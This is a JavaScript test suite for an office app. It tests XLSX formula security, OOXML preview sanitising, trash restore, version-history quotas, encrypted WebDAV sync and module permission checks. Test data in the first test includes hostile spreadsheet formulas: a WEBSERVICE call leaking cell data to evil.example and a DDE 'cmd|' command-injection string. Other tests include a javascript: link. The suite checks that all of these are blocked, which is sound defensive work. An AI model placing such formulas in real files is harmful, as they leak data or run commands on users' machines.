import test from 'node:test';
import assert from 'node:assert/strict';
import { zipSync, unzipSync, strToU8 } from 'fflate';
import { loadTsModule } from './helpers/load-ts.mjs';

const formulaPolicy = await loadTsModule('src/office/xlsx-formula-policy.ts');
const { readXlsx, writeXlsx } = await loadTsModule('src/office/xlsx.ts');
const { blankWorkbook } = await loadTsModule('src/office/schema.ts');
const { createOfficeRepository } = await loadTsModule('src/office/repository.ts');
const ooxmlPreview = await loadTsModule('src/services/ooxml-preview.ts');
const fileRefs = await loadTsModule('src/services/file-references.ts');
const trashHistory = await loadTsModule('src/services/trash-and-history.ts');
const chunkSync = await loadTsModule('src/services/webdav-blob-chunks.ts');
const { syncWallpaperBlobs, MAX_WALLPAPER_BLOB_RAW_BYTES } = await loadTsModule('src/services/webdav-blobs.ts');
const { decryptBackup } = await loadTsModule('src/services/webdav-crypto.ts');
const { mergeThreeWay, extractDeletionTombstones } = await loadTsModule('src/services/sync-three-way.ts');
const { extractSyncPayload } = await loadTsModule('src/services/sync.service.ts');
const { SYNC_SHARD_KEYS } = await loadTsModule('src/services/webdav-shards.ts');
const sdkLifecycle = await loadTsModule('src/sdk/module-lifecycle.ts');

test('1. Excel formula security policy and shared formulas preserve sheet prefixes like Q1!A1 without shifting sheet names', () => {
  const safe = formulaPolicy.evaluateFormulaSecurity('SUM(A1:B5) + ROUND(C1, 2)', { hasCachedValue: true });
  assert.equal(safe.mode, 'preserve');
  assert.equal(safe.formula, '=SUM(A1:B5) + ROUND(C1, 2)');

  const literal = formulaPolicy.evaluateFormulaSecurity('IF(A1="WEBSERVICE(x)", 1, 0)', { hasCachedValue: true });
  assert.equal(literal.mode, 'preserve');

  for (const dangerous of [
    'WEBSERVICE("https://evil.example/leak?x=" & A1)',
    '[other.xlsx]Sheet1!A1',
    'HYPERLINK("https://evil.example", "click")',
    'cmd|\'/c calc\'!A0',
    '\\\\fileserver\\share\\secret.xlsx',
    'CUSTOM_UNKNOWN_FUNC(A1)',
  ]) {
    assert.equal(formulaPolicy.evaluateFormulaSecurity(dangerous, { hasCachedValue: true }).mode, 'downgrade-to-value', dangerous);
    assert.equal(formulaPolicy.evaluateFormulaSecurity(dangerous, { hasCachedValue: false }).mode, 'reject', dangerous);
  }

  // Quoted, unquoted, escaped-quote, and 3D sheet prefixes must NEVER shift as cell addresses.
  assert.equal(
    formulaPolicy.expandSharedFormula({ si: '0', baseRow: 0, baseCol: 0, formula: "='Q1'!A1+1" }, 1, 0),
    "='Q1'!A2+1"
  );
  assert.equal(
    formulaPolicy.expandSharedFormula({ si: '0', baseRow: 0, baseCol: 0, formula: '=Q1!A1+1' }, 1, 0),
    '=Q1!A2+1'
  );
  assert.equal(
    formulaPolicy.expandSharedFormula({ si: '0', baseRow: 0, baseCol: 0, formula: "='Bob''s Q1'!$B$1+C1" }, 1, 1),
    "='Bob''s Q1'!$B$1+D2"
  );
  assert.equal(
    formulaPolicy.expandSharedFormula({ si: '0', baseRow: 0, baseCol: 0, formula: '=Sheet1:Sheet3!A1+1' }, 1, 0),
    '=Sheet1:Sheet3!A2+1'
  );

  const parts = unzipSync(writeXlsx(blankWorkbook('f', 'formula-test')));
  parts['xl/worksheets/sheet1.xml'] = strToU8(
    '<worksheet><sheetData>' +
    '<row r="1"><c r="A1"><v>10</v></c><c r="B1"><f t="shared" si="0" ref="B1:B2">\'Q1\'!A1+1</f><v>11</v></c><c r="C1"><f>WEBSERVICE("https://evil.test")</f><v>42</v></c></row>' +
    '<row r="2"><c r="A2"><v>5</v></c><c r="B2"><f t="shared" si="0"/><v>6</v></c></row>' +
    '</sheetData></worksheet>'
  );
  const bytes = zipSync(parts);

  const valuesOnly = readXlsx(bytes, 'values');
  assert.equal(valuesOnly.data.sheets['sheet-1'].cellData[0][1].f, undefined);

  const preserved = readXlsx(bytes, 'with-formulas', { preserveFormulas: true });
  assert.equal(preserved.preservedFormulas, 2);
  assert.equal(preserved.downgradedFormulas, 1);
  assert.equal(preserved.data.sheets['sheet-1'].cellData[0][1].f, "='Q1'!A1+1");
  assert.equal(preserved.data.sheets['sheet-1'].cellData[1][1].f, "='Q1'!A2+1");
  assert.equal(preserved.data.sheets['sheet-1'].cellData[0][2].v, 42);
  assert.equal(preserved.data.sheets['sheet-1'].cellData[0][2].f, undefined);
});

test('2. OOXML read-only preview parses synthetic DOCX/PPTX cleanly and blocks macros, DTDs, and unsafe links', () => {
  const docxBytes = zipSync({
    '[Content_Types].xml': strToU8('<Types/>'),
    'word/_rels/document.xml.rels': strToU8(
      '<Relationships>' +
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/guide" TargetMode="External"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="javascript:alert(1)" TargetMode="External"/>' +
      '</Relationships>'
    ),
    'word/document.xml': strToU8(
      '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
      '<w:body>' +
      '<w:p><w:pPr><w:pStyle w:val="Heading1"/></w:pPr><w:r><w:t>项目总览</w:t></w:r></w:p>' +
      '<w:p><w:r><w:t>参考</w:t></w:r><w:hyperlink r:id="rId1"><w:r><w:t>文档</w:t></w:r></w:hyperlink><w:hyperlink r:id="rId2"><w:r><w:t>坏链</w:t></w:r></w:hyperlink></w:p>' +
      '<w:p><w:pPr><w:numPr/></w:pPr><w:r><w:t>清单项</w:t></w:r></w:p>' +
      '<w:tbl><w:tr><w:tc><w:p><w:r><w:t>列1</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>列2</w:t></w:r></w:p></w:tc></w:tr></w:tbl>' +
      '</w:body></w:document>'
    ),
  });
  const docx = ooxmlPreview.parseDocxPreview(docxBytes, '设计说明');
  assert.equal(docx.kind, 'docx');
  assert.equal(docx.blocks[0].type, 'heading');
  assert.equal(docx.blocks[1].links.length, 1);
  assert.equal(docx.blocks[1].links[0].href, 'https://example.com/guide');
  assert.equal(docx.blocks[2].type, 'list-item');
  assert.equal(docx.blocks[3].type, 'table');
  assert.match(docx.warnings[0], /HTTP\/HTTPS/);
  assert.match(ooxmlPreview.toPreviewMarkdown(docx), /# 设计说明/);

  const pptxBytes = zipSync({
    '[Content_Types].xml': strToU8('<Types/>'),
    'ppt/_rels/presentation.xml.rels': strToU8(
      '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/></Relationships>'
    ),
    'ppt/presentation.xml': strToU8('<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst></p:presentation>'),
    'ppt/slides/slide1.xml': strToU8(
      '<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">' +
      '<p:cSld><p:spTree>' +
      '<p:sp><p:nvSpPr><p:nvPr><p:ph type="title"/></p:nvPr></p:nvSpPr><p:txBody><a:p><a:r><a:t>第一页标题</a:t></a:r></a:p></p:txBody></p:sp>' +
      '<p:sp><p:txBody><a:p><a:r><a:t>核心要点</a:t></a:r></a:p></p:txBody></p:sp>' +
      '</p:spTree></p:cSld></p:sld>'
    ),
    'ppt/slides/_rels/slide1.xml.rels': strToU8(
      '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/notesSlide" Target="../notesSlides/notesSlide1.xml"/></Relationships>'
    ),
    'ppt/notesSlides/notesSlide1.xml': strToU8('<p:notes xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>演讲提示</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:notes>'),
  });
  const pptx = ooxmlPreview.parsePptxPreview(pptxBytes, '汇报');
  assert.equal(pptx.slides.length, 1);
  assert.equal(pptx.slides[0].title, '第一页标题');
  assert.deepEqual(pptx.slides[0].blocks, ['核心要点']);
  assert.equal(pptx.slides[0].notes, '演讲提示');

  const macroDocx = zipSync({ '[Content_Types].xml': strToU8('<Types/>'), 'word/vbaProject.bin': new Uint8Array([1, 2]) });
  assert.throws(() => ooxmlPreview.parseDocxPreview(macroDocx), /OOXML/);
});

test('3. Transactional trash restore preserves record on target failure, restores original ID/links, and blocks duplicate concurrent restores', async () => {
  assert.deepEqual(SYNC_SHARD_KEYS.file_lifecycle.sort(), ['fileReferencesV1', 'unifiedTrashV1']);

  let trashData;
  let trashQueue = Promise.resolve();
  let now = 1000;
  const trashRepo = trashHistory.createUnifiedTrashRepository({
    read: async () => structuredClone(trashData),
    write: async v => { trashData = structuredClone(v); },
    lock(op) { const r = trashQueue.then(op); trashQueue = r.catch(() => {}); return r; },
    now: () => ++now,
  });

  let officeData;
  let officeQueue = Promise.resolve();
  let seq = 0;
  let failOfficeWrite = true;
  const officeRepo = createOfficeRepository({
    read: async () => structuredClone(officeData),
    write: async v => { if (failOfficeWrite) throw new Error('超出 50 份文档上限'); officeData = structuredClone(v); },
    lock(op) { const r = officeQueue.then(op); officeQueue = r.catch(() => {}); return r; },
    uuid: () => `uuid-${++seq}`,
    now: () => ++now,
  });

  const graph = fileRefs.createReferenceGraph();
  const docId = 'office_orig_1';
  const originalDoc = {
    schemaVersion: 1,
    id: docId,
    name: '关键预算',
    editToken: 'tok-1',
    createdAt: 100,
    updatedAt: 200,
    data: blankWorkbook(docId, '关键预算'),
  };
  const articleRef = { module: 'backpack-article', id: 'art-1' };
  const officeRef = { module: 'office', id: docId };
  const refEdge = graph.link(articleRef, officeRef, 'links-to', 10);
  const payload = extractSyncPayload({ fileReferencesV1: [refEdge] });
  assert.equal(payload.sanitized.fileReferencesV1.length, 1);

  const trashed = await trashRepo.moveToTrash(officeRef, originalDoc.name, originalDoc);
  assert.equal((await trashRepo.list()).length, 1);

  // Fault test: target write fails -> trash record MUST still exist (zero data loss!).
  await assert.rejects(
    trashRepo.restoreTransactional(trashed.trashId, {
      activeExists: async () => false,
      async commitTarget({ origin, snapshot }) {
        await officeRepo.create(snapshot.name, snapshot.data, origin.id);
      },
    }),
    /50 份/
  );
  assert.equal((await trashRepo.list()).length, 1, 'Failed restore must NEVER delete trash record');

  // Concurrent duplicate restore guard
  failOfficeWrite = false;
  let releaseGate, enteredGate;
  const entered = new Promise(r => { enteredGate = r; });
  const gate = new Promise(r => { releaseGate = r; });
  const firstRestore = trashRepo.restoreTransactional(trashed.trashId, {
    activeExists: async origin => (await officeRepo.load()).some(d => d.id === origin.id),
    async commitTarget({ origin, snapshot }) {
      enteredGate();
      await gate;
      await officeRepo.create(snapshot.name, snapshot.data, origin.id);
    },
  });
  await entered;
  await assert.rejects(
    trashRepo.restoreTransactional(trashed.trashId, {
      activeExists: async () => false,
      async commitTarget() {},
    }),
    /正在恢复中/
  );
  releaseGate();
  const restored = await firstRestore;
  assert.equal(restored.origin.id, docId, 'Original ID must be preserved when there is no conflict');
  assert.equal((await trashRepo.list()).length, 0);
  assert.equal((await officeRepo.load())[0].id, docId);
  assert.equal(graph.reconcile(ref => ref.module !== 'office' || ref.id === docId).danglingTarget.length, 0);

  // Conflict check + tombstone propagation
  const trashedDup = await trashRepo.moveToTrash(officeRef, originalDoc.name, originalDoc);
  await assert.rejects(
    trashRepo.restoreTransactional(trashedDup.trashId, {
      activeExists: async origin => (await officeRepo.load()).some(d => d.id === origin.id),
      async commitTarget() {},
    }),
    /拒绝静默覆盖/
  );
  assert.equal((await trashRepo.list()).length, 1);

  const base = { unifiedTrashV1: [trashedDup] };
  const localPurged = { unifiedTrashV1: [] };
  const merged = mergeThreeWay(base, localPurged, base, { localTombstones: extractDeletionTombstones(base, localPurged) });
  assert.equal(merged.merged.unifiedTrashV1.length, 0);
  assert.ok(merged.tombstones.unifiedTrashV1[trashedDup.trashId]);
});

test('4. Version history strictly enforces count and byte ceilings even when all revisions are pinned', async () => {
  const origin = { module: 'office', id: 'doc-quota' };
  const history = trashHistory.createVersionHistoryStore({ maxPerDocument: 2, maxTotalBytes: 1024 });

  const r1 = await history.recordWithReport(origin, { text: 'a'.repeat(120) }, { now: 1, pinned: true });
  assert.equal(r1.evictedCount, 0);
  // Identical unpinned content deduplicates
  assert.equal(await history.record(origin, { text: 'a'.repeat(120) }, { now: 2 }), null);

  await history.recordWithReport(origin, { text: 'b'.repeat(120) }, { now: 3, pinned: true });
  const r3 = await history.recordWithReport(origin, { text: 'c'.repeat(120) }, { now: 4, pinned: true });
  const r4 = await history.recordWithReport(origin, { text: 'd'.repeat(120) }, { now: 5, pinned: true });

  assert.ok(history.list(origin).length <= 2, 'Pinned revisions must not exceed maxPerDocument');
  assert.ok(history.totalBytes() <= 1024, 'Pinned revisions must not exceed maxTotalBytes');
  assert.ok(r3.evictedCount >= 1 || r4.evictedCount >= 1);
  assert.match(r4.quotaWarning, /已自动淘汰/);

  // Cross-document global byte ceiling enforcement
  const other = { module: 'office', id: 'doc-other' };
  await history.recordWithReport(other, { text: 'e'.repeat(300) }, { now: 6, pinned: true });
  await history.recordWithReport(other, { text: 'f'.repeat(300) }, { now: 7, pinned: true });
  assert.ok(history.totalBytes() <= 1024, 'Cross-document pinned revisions must obey maxTotalBytes');

  // Single oversized snapshot rejects without corrupting stored history
  const beforeCount = history.list(other).length;
  await assert.rejects(
    history.recordWithReport(other, { text: 'z'.repeat(1200) }, { now: 8, pinned: true }),
    /超过版本历史总容量上限/
  );
  assert.equal(history.list(other).length, beforeCount);

  // Rollback creates pre-restore checkpoint and manual delete works
  await history.recordWithReport(other, { text: 'unpinned-draft' }, { now: 8, pinned: false });
  const targetRev = history.list(other).find(item => item.pinned);
  const rollback = await history.rollbackTo(other, targetRev.revisionId, { text: 'current' }, 9);
  assert.equal(rollback.safetyCheckpoint.reason, 'pre-restore');
  assert.equal(history.removeRevision(other, rollback.safetyCheckpoint.revisionId), true);
  assert.equal(history.clearDocument(other), true);
  assert.equal(history.clearDocument(other), false);
  assert.equal(history.list(other).length, 0);
});

test('5. WebDAV chunked blob sync isolates plaintext vs encrypted scopes and handles passphrase rotation safely', async () => {
  const store = new Map();
  const chunkKey = (hash, scope) => `${scope}:${hash}`;
  const transport = {
    async hasChunk(hash, scope) { return store.has(chunkKey(hash, scope)); },
    async putChunk(hash, scope, body) { store.set(chunkKey(hash, scope), body); },
    async getChunk(hash, scope) { return store.get(chunkKey(hash, scope)) ?? null; },
  };

  const partA = new Uint8Array(2048).fill(7);
  const partB = new Uint8Array(2048).fill(9);
  const sameBytes = new Uint8Array([...partA, ...partB]);

  // 1) Upload plaintext first
  const plainUp = await chunkSync.uploadChunkedBlob({
    bytes: sameBytes,
    chunkSize: 2048,
    passphrase: null,
    transport,
  });
  assert.equal(plainUp.manifest.encrypted, false);
  assert.equal(plainUp.manifest.keyScope, 'plain');
  assert.equal(plainUp.uploadedChunks, 2);

  // 2) Upload SAME bytes with encryption enabled -> MUST NOT reuse plaintext chunks!
  const encUpA = await chunkSync.uploadChunkedBlob({
    bytes: sameBytes,
    chunkSize: 2048,
    passphrase: 'passphrase-alpha-123',
    transport,
  });
  assert.equal(encUpA.manifest.encrypted, true);
  assert.notEqual(encUpA.manifest.keyScope, 'plain');
  assert.equal(encUpA.uploadedChunks, 2, 'Encrypted upload must never reuse plaintext chunks');
  assert.equal(encUpA.reusedChunks, 0);

  // 3) Restoring with passphrase-alpha-123 succeeds
  assert.deepEqual(
    await chunkSync.downloadChunkedBlob({ manifest: encUpA.manifest, passphrase: 'passphrase-alpha-123', transport }),
    sameBytes
  );
  // Wrong passphrase fails keyScope integrity before decryption
  await assert.rejects(
    chunkSync.downloadChunkedBlob({ manifest: encUpA.manifest, passphrase: 'passphrase-beta-999', transport }),
    /密钥环境不匹配/
  );

  // 4) End-to-end syncWallpaperBlobs passphrase rotation on >14 MB payload
  const bigBytes = new Uint8Array(MAX_WALLPAPER_BLOB_RAW_BYTES + 4096);
  for (let i = 0; i < 4096; i++) bigBytes[i] = i % 251;
  const bigBlob = new Blob([bigBytes], { type: 'application/octet-stream' });
  const cloud = new Map();
  const dbA = new Map([['bg-chunked', bigBlob]]);
  const dbB = new Map();
  const settings = { heroBackground: { type: 'db', storageKey: 'bg-chunked' } };

  let activePassphrase = null;
  const webdavTransport = {
    async fetchDecoded(url) {
      const raw = cloud.get(url);
      if (!raw) return { ok: false, notFound: true };
      const parsed = JSON.parse(raw);
      if (activePassphrase) return { ok: true, encrypted: true, data: await decryptBackup(parsed, activePassphrase) };
      return { ok: true, encrypted: false, data: parsed };
    },
    async fetchRaw(url) {
      return cloud.get(url) ?? null;
    },
    async putJson(url, json) {
      cloud.set(url, json);
      return new Response(null, { status: 201 });
    },
  };

  // Upload plaintext first via syncWallpaperBlobs
  const upPlain = await syncWallpaperBlobs({
    manifestUrl: 'https://dav.example.test/dav/settings.json',
    passphrase: null,
    settings,
    allowChunked: true,
    chunkSize: 4 * 1024 * 1024,
    transport: webdavTransport,
    db: { get: async k => dbA.get(k) ?? null, put: async (v, k) => { dbA.set(k, v); } },
  });
  assert.equal(upPlain.blobs['bg-chunked'].encrypted, false);
  assert.equal(upPlain.blobs['bg-chunked'].keyScope, 'plain');

  // Enable encryption on same payload -> must migrate/re-upload instead of skipping!
  activePassphrase = 'rotate-pass-123';
  const upEncrypted = await syncWallpaperBlobs({
    manifestUrl: 'https://dav.example.test/dav/settings.json',
    passphrase: activePassphrase,
    settings,
    existingBlobs: upPlain.blobs,
    allowChunked: true,
    chunkSize: 4 * 1024 * 1024,
    transport: webdavTransport,
    db: { get: async k => dbA.get(k) ?? null, put: async (v, k) => { dbA.set(k, v); } },
  });
  assert.equal(upEncrypted.uploadedCount, 1);
  assert.equal(upEncrypted.blobs['bg-chunked'].encrypted, true);
  assert.notEqual(upEncrypted.blobs['bg-chunked'].keyScope, 'plain');

  // Restore on device B using activePassphrase
  const down = await syncWallpaperBlobs({
    manifestUrl: 'https://dav.example.test/dav/settings.json',
    passphrase: activePassphrase,
    settings,
    existingBlobs: upEncrypted.blobs,
    allowChunked: true,
    transport: webdavTransport,
    db: { get: async k => dbB.get(k) ?? null, put: async (v, k) => { dbB.set(k, v); } },
  });
  assert.equal(down.downloadedCount, 1);
  assert.equal(dbB.get('bg-chunked').size, bigBytes.length);

  // Scoped GC keeps plain & encrypted scopes distinct
  const now = 10_000_000_000;
  const gc = chunkSync.selectGarbageChunks(
    [encUpA.manifest],
    [
      { hash: encUpA.manifest.chunks[0].hash, keyScope: encUpA.manifest.keyScope, createdAt: 0 },
      { hash: plainUp.manifest.chunks[0].hash, keyScope: 'plain', createdAt: 0 },
    ],
    now
  );
  assert.deepEqual(gc, [plainUp.manifest.chunks[0].hash]);
});

test('6. SDK capability broker & scoped storage enforce declared bounds and lifecycle controller guards dirty unmount', async () => {
  const broker = sdkLifecycle.createModuleCapabilityBroker(
    {
      id: 'office',
      settingsKeys: ['officeDocumentsV1'],
      sharedReadKeys: ['theme'],
      capabilities: ['storage:own-keys', 'storage:shared-read', 'network:fixed-origin:https://api.github.com', 'native:stdio'],
    },
    {
      isEnabled: () => true,
      promptGrant: async () => false,
    }
  );

  const backing = { theme: 'dark', officeDocumentsV1: [], ghToken: 'secret' };
  const scopedStorage = sdkLifecycle.createScopedModuleStorage(broker, {
    read: async keys => Object.fromEntries(keys.map(k => [k, backing[k]])),
    write: async values => { Object.assign(backing, values); },
  });

  assert.deepEqual(await scopedStorage.read(['theme']), { theme: 'dark' });
  await assert.rejects(scopedStorage.read(['ghToken']), /未授权共享键/);
  await scopedStorage.write({ officeDocumentsV1: [{ id: '1' }] });
  await assert.rejects(scopedStorage.write({ theme: 'light' }), /未归属存储键/);

  await broker.assertNetworkRequest('https://api.github.com/user');
  await assert.rejects(broker.assertNetworkRequest('https://evil.example/data'), /未声明权限/);
  await assert.rejects(broker.assertCapability('native:stdio'), /未授权/);

  let dirty = true;
  let disposed = 0;
  const controller = sdkLifecycle.createModuleLifecycleController('office', {
    async loadView(signal) {
      await new Promise((resolve, reject) => {
        const timer = setTimeout(resolve, 25);
        signal.addEventListener('abort', () => { clearTimeout(timer); reject(signal.reason); }, { once: true });
      });
    },
    canUnmount: () => !dirty,
    dispose: () => { disposed++; },
  });

  const opening = controller.open();
  controller.hide();
  assert.equal(await opening, false);
  assert.equal(controller.state, 'unloaded');
  assert.equal(disposed, 1);

  assert.equal(await controller.open(), true);
  assert.equal(controller.state, 'active');
  const blocked = await controller.quit();
  assert.equal(blocked.unmounted, false);
  assert.equal(controller.state, 'active');

  dirty = false;
  const allowed = await controller.quit();
  assert.equal(allowed.unmounted, true);
  assert.equal(controller.state, 'unloaded');
});
